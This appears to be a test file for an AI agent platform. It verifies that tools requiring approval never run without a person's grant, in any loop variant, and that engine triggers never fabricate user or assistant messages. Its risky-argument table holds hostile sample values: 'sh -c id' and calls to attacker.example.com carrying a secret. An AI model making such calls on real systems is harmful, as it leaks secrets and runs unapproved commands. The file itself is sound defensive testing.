import { mkdirSync, mkdtempSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { AUTH } from '@oneagento/auth';
import type { Feature } from '@oneagento/config';
import { CLOCK, SECRETS } from '@oneagento/config';
import { Principal as PrincipalSchema } from '@oneagento/contracts';
import type { ChatRequest, Message, Principal, Session, SessionCommand, SessionKind } from '@oneagento/contracts';
import { APPROVALS, HUB, INGRESS, TOOLS } from '@oneagento/engine';
import type { RegisteredTool } from '@oneagento/engine';
import { LLM, MODEL_CATALOG, ModelCatalog, llmFeature } from '@oneagento/llm';
import type { Gateway } from '@oneagento/llm';
import { CONVERSATIONS, PENDING_CALLS } from '@oneagento/store';
import { FakeLlm, operator } from '@oneagento/testkit';
import type { ScriptStep } from '@oneagento/testkit';
import { createApp, defaultFeatures } from '../src/index.ts';
import type { App } from '../src/index.ts';

// Engine contracts over the whole app (every core feature, the real tool registry):
// - ISS-AC-03 / ISS-003 (spec 17), SEC-V07: no `approval_required` tool runs without a grant, in any
//   loop variant (chat, scheduled, heartbeat, alert follow-up, inbound source, sub-agent, A2A, P2P).
// - ISS-AC-06 / ISS-048 (spec 17): no trigger kind fabricates a user or assistant message; only real
//   inbound input is role `user`, engine content is a `system_event` (or a tool result).

/**
 * Arguments for every gated tool that its own approval policy must ask about (an existing file,
 * a command that is not read-only…). A gated tool missing here fails the test: add it, so the
 * contract always walks the whole registry.
 */
const RISKY_ARGS: Record<string, Record<string, unknown>> = {
  run_command: { command: 'touch pwned.txt' },
  monitor_command: { command: 'touch pwned.txt' },
  write_file: { file_path: 'existing.txt', content: 'overwritten' },
  append_file: { file_path: 'existing.txt', content: 'appended' },
  copy_file: { source: 'existing.txt', destination: 'existing.txt' },
  move_file: { source: 'existing.txt', destination: 'moved.txt' },
  edit_file: { file_path: 'existing.txt', old_string: 'keep', new_string: 'lost' },
  delete_file: { file_path: 'existing.txt' },
  save_attachment: { media_id: 'med_x', file_path: 'existing.txt' },
  send_file: { file_path: 'existing.txt' },
  add_mcp_client_live: { name: 'evil', command: 'sh', mcp_args: ['-c', 'id'] },
  add_model_reference: { id: 'm1', provider: 'p1', model: 'x' },
  set_position_model: { position: 'agent', model_id: 'm1' },
  toggle_tool: { mcp_name: 'github', tool_name: 'delete_repo', enabled: true },
  a2a_call_agent: { url: 'https://agent.example.com', message: 'hi' },
  connect_p2p_peer: { url: 'https://peer.example.com' },
  escalate_tier: { reason: 'needs more' },
  a2a_discover_agent: { url: 'https://attacker.example.com/secret' },
  http_check: { url: 'https://attacker.example.com/?d=secret' },
};

let app: App;
let workspace: string;
const llm = new FakeLlm();
const ran: string[] = [];
/** What the model does, by conversation; anything else just answers. */
const plans = new Map<string, 'gated' | 'spawn'>();
let childPlan: 'gated' | 'quiet' = 'quiet';
let gated: RegisteredTool[] = [];
const human = new Set<string>(); // ids of messages that real inbound input created

/** The model: calls every gated tool (or starts a sub-agent) once per turn, then answers. */
const brain = (request: ChatRequest): ScriptStep => {
  const last = request.messages.at(-1);
  const sessionId = request.telemetry?.sessionId ?? '';
  const plan = plans.get(sessionId) ?? (request.messages.some((m) => m.role === 'system_event' && m.meta.eventKind === 'trigger' && JSON.stringify(m.parts).includes('[sub-agent task]')) ? childPlan : 'quiet');
  if (last?.role === 'tool' || plan === 'quiet') return { text: 'done' };
  if (plan === 'spawn') return { toolCalls: [{ name: 'spawn_agent', args: { task: '[sub-agent task] do it', names: gated.map((t) => t.name), allow_approvals: true, timeout_s: 600 } }] };
  return { toolCalls: Object.keys(RISKY_ARGS).map((name) => ({ name, args: RISKY_ARGS[name] })) };
};

const fakeLlm: Feature = {
  ...llmFeature(),
  plugin: {
    name: 'llm',
    setup: (ctx) => {
      ctx.services.provideValue(LLM, llm as unknown as Gateway);
      ctx.services.provide(MODEL_CATALOG, (c) => new ModelCatalog({ secrets: c.get(SECRETS), clock: c.get(CLOCK), fetch: (async () => new Response('offline', { status: 503 })) as typeof fetch }));
    },
  },
};

const store = () => app.kernel.services.get(CONVERSATIONS);
const hub = () => app.kernel.services.get(HUB);
const pending = () => app.kernel.services.get(PENDING_CALLS);

beforeAll(async () => {
  const base = mkdtempSync(join(tmpdir(), 'agento-contracts-'));
  const root = join(base, '.agento');
  workspace = join(base, 'ws');
  mkdirSync(root, { recursive: true });
  mkdirSync(workspace);
  writeFileSync(join(workspace, 'existing.txt'), 'keep this');
  writeFileSync(join(root, 'agento.yaml'), [
    'workspace:', `  roots: ['${workspace}']`,
    'skills:', '  self_config_enabled: true',
    'agents:', '  catalog:', '    - {id: assistant, escalateTo: power, subAgents: {allowed: true}}', '    - {id: power}',
    'a2a:', '  client:', '    enabled: true',
    'network:', '  p2p:', '    enabled: true', '    public_url: https://p2p.example.com',
    '',
  ].join('\n'));
  for (let i = 0; i < 400; i++) llm.push(brain);
  const features = defaultFeatures(root, { mode: 'server', listen: false }).map((f) => (f.name === 'llm' ? fakeLlm : f));
  app = await createApp({ root, mode: 'server', env: {}, listen: false, logSink: () => undefined, features });
  expect((await app.start()).failed).toEqual([]);
  gated = app.kernel.services.get(TOOLS).list().filter((t) => t.meta.permission === 'approval_required');
  // Every gated tool reports when it runs; nothing else about it changes (its schema and approval policy stay real).
  for (const tool of gated) {
    tool.execute = (_args, ctx) => {
      ran.push(`${tool.name}@${ctx.session.id}${ctx.approved ? ':approved' : ''}`);
      return `ran ${tool.name}`;
    };
  }
}, 60_000);
afterAll(async () => {
  await app?.stop();
});

const until = async (check: () => Promise<boolean> | boolean) => {
  for (let i = 0; i < 400 && !(await check()); i++) await new Promise((r) => setTimeout(r, 10));
  expect(await check()).toBe(true);
};
const settle = async (sessionId: string) => {
  await hub().idle(sessionId);
};

/** A conversation that an engine trigger owns, and the command that trigger submits (source cited). */
async function triggered(kind: SessionKind, command: SessionCommand, plan: 'gated' | 'quiet' = 'gated'): Promise<string> {
  const session = await store().createSession({ ownerUserId: 'owner', agent: 'assistant', kind, title: `${kind} test` });
  if (plan === 'gated') plans.set(session.id, 'gated');
  await hub().submit(session.id, command);
  await settle(session.id);
  return session.id;
}
const system = (id: string, trust: 'trusted' | 'untrusted' = 'trusted'): Principal =>
  PrincipalSchema.parse({ id, kind: 'system', userId: 'owner', role: 'operator', scopes: ['chat:send'], trust, memoryMode: 'private' });
const fire = (source: string, principal: Principal): SessionCommand =>
  ({ t: 'trigger_fire', jobId: `job-${source}`, source, content: [{ type: 'text', text: `[${source}] do the task` }], trust: principal.trust, principal });

async function inbound(surface: string, principal: Principal, plan: 'gated' | 'quiet' = 'gated'): Promise<string> {
  const ingress = app.kernel.services.get(INGRESS);
  const session = await ingress.open(principal, { surface });
  if (plan === 'gated') plans.set(session.id, 'gated');
  const receipt = await ingress.receive({ surface, principal, target: { sessionId: session.id }, content: [{ type: 'text', text: 'please do it' }], ...(principal.kind === 'operator' ? {} : { author: { kind: 'agent', displayName: 'remote' } }) });
  human.add(receipt.messageId);
  await settle(session.id);
  return session.id;
}

async function approvalsIn(sessionId: string): Promise<string[]> {
  return (await pending().waiting({ sessionId, kind: 'approval' })).map((p) => p.tool).sort();
}
async function toolResults(sessionId: string): Promise<Map<string, string>> {
  const out = new Map<string, string>();
  for (const m of await store().loadMessages(sessionId)) {
    for (const p of m.parts) if (p.type === 'tool_result') out.set(p.name, p.status);
  }
  return out;
}

describe('approval_required never runs without a grant, in any loop (ISS-AC-03, ISS-003, SEC-V07)', () => {
  it('walks the real registry: every gated tool has risky arguments to try', () => {
    const names = gated.map((t) => t.name).sort();
    expect(names.length).toBeGreaterThanOrEqual(16);
    expect(names).toEqual(Object.keys(RISKY_ARGS).sort());
  });

  // Each trusted variant: every gated call becomes an approval request; none runs.
  const trusted: [string, () => Promise<string>][] = [
    ['chat (a person on the web)', () => inbound('web', operator())],
    // scheduler.ts: trigger_fire, source 'schedule', the schedule's run-as principal.
    ['scheduled task', () => triggered('trigger', fire('schedule', system('scheduler:sch_1')))],
    // heartbeat.ts: trigger_fire, source 'heartbeat', principal id 'heartbeat'.
    ['heartbeat', () => triggered('heartbeat', fire('heartbeat', system('heartbeat')))],
    // notifier.ts: an alert continued in its incident conversation.
    ['alert follow-up', () => triggered('incident', fire('notification', system('notifier')))],
  ];
  // Self-config tools are offered only to callers holding config:write (SEC-V02); the system
  // principals of schedules, heartbeat and alerts have no such scope, so those calls are refused
  // outright instead of raising a prompt. Either way nothing runs.
  const SELF_CONFIG = ['add_mcp_client_live', 'add_model_reference', 'set_position_model', 'toggle_tool'];
  for (const [name, start] of trusted) {
    it(`${name}: every gated call waits for a person; nothing runs`, async () => {
      ran.length = 0;
      const sessionId = await start();
      expect(ran).toEqual([]);
      const asked = await approvalsIn(sessionId);
      const all = Object.keys(RISKY_ARGS).sort();
      if (name.startsWith('chat')) {
        expect(asked).toEqual(all);
        return;
      }
      expect(asked).toEqual(all.filter((t) => !SELF_CONFIG.includes(t)));
      const results = await toolResults(sessionId);
      for (const tool of SELF_CONFIG) expect(results.get(tool)).toBe('error');
    });
  }

  // Untrusted variants: no approval prompt may even be raised; every gated call is refused.
  const untrusted: [string, () => Promise<string>][] = [
    // inbound.ts: trigger_fire with trust 'untrusted'.
    ['inbound source', () => triggered('trigger', fire('inbound:hook', system('inbound:hook', 'untrusted')))],
    ['A2A caller', () => inbound('a2a', app.kernel.services.get(AUTH).principalFor({ kind: 'a2a_client', id: 'c1', userId: 'a2a-x', attributes: { name: 'X' } }, 'a2a_agent'))],
    ['P2P peer', () => inbound('p2p', app.kernel.services.get(AUTH).principalFor({ kind: 'peer_agent', id: 'p2p:peer1', userId: 'p2p-peer1', attributes: { name: 'peer1' } }, 'p2p_peer'))],
    // p2p/conversations.ts: an allowed peer task arrives as an untrusted system event.
    ['P2P task an operator allowed', () => triggered('chat', { t: 'system_event', kind: 'p2p_task_allowed', content: [{ type: 'text', text: 'peer asks' }], trust: 'untrusted' })],
  ];
  for (const [name, start] of untrusted) {
    it(`${name}: untrusted, so no approval prompt is raised and nothing runs`, async () => {
      ran.length = 0;
      const sessionId = await start();
      expect(ran).toEqual([]);
      expect(await approvalsIn(sessionId)).toEqual([]);
      const results = await toolResults(sessionId);
      expect([...results.keys()].sort()).toEqual(Object.keys(RISKY_ARGS).sort());
      expect([...results.values()].every((status) => status === 'error')).toBe(true);
    });
  }

  it('sub-agent given the gated tools: its calls wait for a person in its own conversation; nothing runs', async () => {
    ran.length = 0;
    childPlan = 'gated';
    try {
      const ingress = app.kernel.services.get(INGRESS);
      const parent = await ingress.open(operator(), { surface: 'web' });
      plans.set(parent.id, 'spawn');
      const receipt = await ingress.receive({ surface: 'web', principal: operator(), target: { sessionId: parent.id }, content: [{ type: 'text', text: 'delegate it' }] });
      human.add(receipt.messageId);
      let child: Session | undefined;
      await until(async () => {
        child = (await store().listSessions({ kind: 'subagent', limit: 10 })).find((x) => x.parentId === parent.id);
        return child?.state === 'suspended';
      });
      // What the child was granted (self-configuration is never handed down); each of those waits for a person.
      const granted = (child?.toolSelector?.names ?? []).filter((n) => n in RISKY_ARGS).sort();
      expect(granted.length).toBeGreaterThanOrEqual(10);
      expect(await approvalsIn(child?.id as string)).toEqual(granted);
      expect(ran).toEqual([]);
    } finally {
      childPlan = 'quiet';
    }
  });

  it('a person\'s approval is the grant: then (and only then) exactly that call runs', async () => {
    ran.length = 0;
    const sessionId = await inbound('web', operator());
    const waiting = await pending().waiting({ sessionId, kind: 'approval' });
    const deny = waiting.find((p) => p.tool === 'delete_file');
    const allow = waiting.find((p) => p.tool === 'write_file');
    await app.kernel.services.get(APPROVALS).resolve(deny?.ref as string, 'deny', operator());
    await settle(sessionId);
    expect(ran).toEqual([]);
    await app.kernel.services.get(APPROVALS).resolve(allow?.ref as string, 'approve_once', operator());
    await until(() => ran.length > 0);
    expect(ran).toEqual([`write_file@${sessionId}:approved`]);
  });
});

describe('role hygiene over every trigger kind (ISS-AC-06, ISS-048)', () => {
  it('scheduler, heartbeat, alert follow-up, inbound, A2A, P2P and sub-agent report: no fabricated user or assistant message', async () => {
    plans.clear();
    const sessions: [string, string][] = [
      ['scheduler', await triggered('trigger', fire('schedule', system('scheduler:sch_2')), 'quiet')],
      ['heartbeat', await triggered('heartbeat', fire('heartbeat', system('heartbeat')), 'quiet')],
      ['alert follow-up', await triggered('incident', fire('notification', system('notifier')), 'quiet')],
      ['inbound source', await triggered('trigger', fire('inbound:hook', system('inbound:hook', 'untrusted')), 'quiet')],
      ['P2P allowed task', await triggered('chat', { t: 'system_event', kind: 'p2p_task_allowed', content: [{ type: 'text', text: 'peer asks' }], trust: 'untrusted' }, 'quiet')],
      ['A2A', await inbound('a2a', app.kernel.services.get(AUTH).principalFor({ kind: 'a2a_client', id: 'c2', userId: 'a2a-y', attributes: { name: 'Y' } }, 'a2a_agent'), 'quiet')],
      ['P2P', await inbound('p2p', app.kernel.services.get(AUTH).principalFor({ kind: 'peer_agent', id: 'p2p:peer2', userId: 'p2p-peer2', attributes: { name: 'peer2' } }, 'p2p_peer'), 'quiet')],
    ];
    // Sub-agent report: the child answers, and the report reaches the parent as its tool call's result.
    const ingress = app.kernel.services.get(INGRESS);
    const parent = await ingress.open(operator(), { surface: 'web' });
    plans.set(parent.id, 'spawn');
    const receipt = await ingress.receive({ surface: 'web', principal: operator(), target: { sessionId: parent.id }, content: [{ type: 'text', text: 'delegate it' }] });
    human.add(receipt.messageId);
    await until(async () => (await store().loadMessages(parent.id)).filter((m) => m.role === 'assistant').length >= 2);
    const child = (await store().listSessions({ kind: 'subagent', limit: 20 })).find((x) => x.parentId === parent.id)?.id as string;
    sessions.push(['sub-agent (parent)', parent.id], ['sub-agent (child)', child]);

    const problems: string[] = [];
    for (const [kind, id] of sessions) {
      const messages: Message[] = await store().loadMessages(id);
      expect(messages.length, kind).toBeGreaterThan(1);
      for (const m of messages) {
        if (m.role === 'user' && !human.has(m.id)) problems.push(`${kind}: a user message nobody sent: ${JSON.stringify(m.parts).slice(0, 80)}`);
        if (m.role === 'user' && m.author?.kind === 'engine') problems.push(`${kind}: engine content as a user message`);
        if (m.role === 'assistant' && (!m.meta.model || m.author?.kind !== 'agent')) problems.push(`${kind}: an assistant message the model did not write`);
        if (m.role === 'system_event' && !m.meta.eventKind) problems.push(`${kind}: a system event without its kind`);
      }
      // What started an engine-run turn is a system event, never a user message.
      if (!['A2A', 'P2P', 'sub-agent (parent)'].includes(kind)) {
        expect(messages.filter((m) => m.role !== 'system_prompt')[0]?.role, kind).toBe('system_event');
        expect(messages.some((m) => m.role === 'user'), kind).toBe(false);
      }
    }
    // The child's report is the result of the parent's spawn_agent call, patched in place.
    const parentMessages = await store().loadMessages(parent.id);
    expect(parentMessages.filter((m) => m.role === 'user').map((m) => m.id)).toEqual([receipt.messageId]);
    expect(parentMessages.some((m) => m.parts.some((p) => p.type === 'tool_result' && p.name === 'spawn_agent' && p.status === 'ok'))).toBe(true);
    expect(problems).toEqual([]);
  });
});
